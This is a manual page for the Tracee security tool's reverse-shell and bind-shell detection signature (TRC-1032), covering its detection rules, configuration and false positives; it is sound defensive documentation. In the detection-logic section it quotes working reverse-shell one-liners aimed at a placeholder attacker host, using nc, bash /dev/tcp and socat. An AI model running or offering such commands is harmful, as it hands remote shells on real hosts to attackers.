---
title: TRACEE-REVERSE-SHELL
section: 1
header: Tracee Event Manual
---

## NAME

**reverse_shell** - reverse and bind shell detection

## DESCRIPTION

Triggered when a process runs an interactive shell over a network socket. In a reverse shell the compromised host connects out to the attacker and hands a shell to that connection, which is why it usually passes firewalls that would block an inbound session. The same detection also covers bind shells, where a shell is attached to an accepted connection instead.

Unlike **stdio_over_socket** (TRC-101), which only reports the file descriptor duplication itself, this event correlates process execution with network activity and reports the technique that was observed. Each rule works on its own, so a shell is still reported when one of the individual indicators is missing.

## SIGNATURE METADATA

- **ID**: TRC-1032
- **Version**: 1
- **Severity**: 3 (High) for stdio on a socket, 2 (Medium) for the correlation rules
- **Category**: execution
- **Technique**: Unix Shell
- **MITRE ATT&CK**: T1059.004

## EVENT SETS

**detectors**, **default**

## DATA FIELDS

**detection_method** (*string*)
: The rule that fired: `exec_with_socket_stdio`, `socket_on_stdio_fd`, `shell_socket_connect` or `relay_tool_spawned_shell`

**remote_ip** (*string*)
: Peer address of the socket, when known

**remote_port** (*uint32*)
: Peer port of the socket, when known

**file_descriptor** (*int32*)
: The standard descriptor the socket was placed on (0=stdin, 1=stdout, 2=stderr)

**binary_path** (*string*)
: Path of the executed program

**parent_comm** (*string*)
: Name of the process that spawned the shell

**stdin_path** (*string*)
: Path of the file behind the shell's stdin

## DEPENDENCIES

**System Events:**

- sched_process_exec (required): Process execution, including the type of the inherited stdin
- security_socket_connect (required): Outbound socket connections
- socket_dup (required): Duplication of sockets onto other file descriptors

**Data Stores:**

- process (optional): Resolves the parent of an exec'ing process. Without it, the `relay_tool_spawned_shell` rule is inactive; the other rules are unaffected.

## DETECTION LOGIC

Four independent rules:

1. **exec_with_socket_stdio** - a shell or interpreter is executed while its stdin is a socket. This is the shape left behind by `nc -e /bin/sh`, `socat ... EXEC:/bin/sh` and by any payload that redirects stdio before exec'ing a shell, including bind shells.

2. **socket_on_stdio_fd** - an internet socket is duplicated onto file descriptor 0, 1 or 2, or is connected on one of them. Unix sockets on standard descriptors are ignored, since service output wired to journald looks exactly like that. When the socket address cannot be read from the event, a recent outbound connection of the same process is used instead.

3. **shell_socket_connect** - a shell process opens an outbound connection itself. Shells have no reason to speak TCP or UDP, so this is bash's `/dev/tcp` redirection: `bash -i >& /dev/tcp/attacker/4444 0>&1`.

4. **relay_tool_spawned_shell** - a relay tool (socat, nc, python, perl, ...) connects out and then spawns a shell. This catches shells relayed over a pty, such as `socat TCP:attacker:4444 EXEC:/bin/bash,pty,stderr`, where the shell's own stdio is a terminal rather than the socket.

A process instance is reported at most once per rule, so redirecting all three descriptors produces a single finding.

## CONFIGURATION

The detector reads the optional keys below from its detector configuration. Tracee does not expose per-detector configuration on the command line yet, so today these values are the defaults:

| Key | Default | Meaning |
|-----|---------|---------|
| `detect_shell_connect` | `true` | Enable the `shell_socket_connect` rule |
| `detect_relay_shell` | `true` | Enable the `relay_tool_spawned_shell` rule |
| `connect_window_seconds` | `60` | How long an outbound connection stays available for correlation |
| `max_tracked_processes` | `8192` | Upper bound on tracked processes |
| `extra_shells` | - | Comma separated shell names to add |
| `extra_relay_tools` | - | Comma separated relay tool names to add |
| `ignore_exec_parents` | `inetd,systemd,xinetd` | Parents whose socket-activated children are not reported |

## USE CASES

- **Intrusion detection**: Identify active reverse shell sessions

- **Incident response**: Recognize the technique used, not only that stdio was redirected

- **Container security**: Detect shells handed out of a container over the network

- **Forensic investigation**: Track the peer address an attacker interacted from

## LEGITIMATE SCENARIOS

- **Socket activated services**: inetd, xinetd and systemd start services with a socket on stdin. Their children are ignored by default via `ignore_exec_parents`.

- **Health checks in shell scripts**: patterns like `bash -c 'echo > /dev/tcp/db/5432'` (for example `wait-for-it.sh`) trigger `shell_socket_connect`. Disable that rule if such scripts are common in the environment.

- **Remote development tooling**: agents that connect out and then open a terminal may trigger `relay_tool_spawned_shell`.

## RELATED EVENTS

- **stdio_over_socket**: Reports stdio redirection over a socket (TRC-101)
- **illegitimate_shell**: Web server spawning a shell (TRC-1016)
- **sched_process_exec**: Process execution context
- **security_socket_connect**: Outbound socket connections
- **socket_dup**: Socket duplication
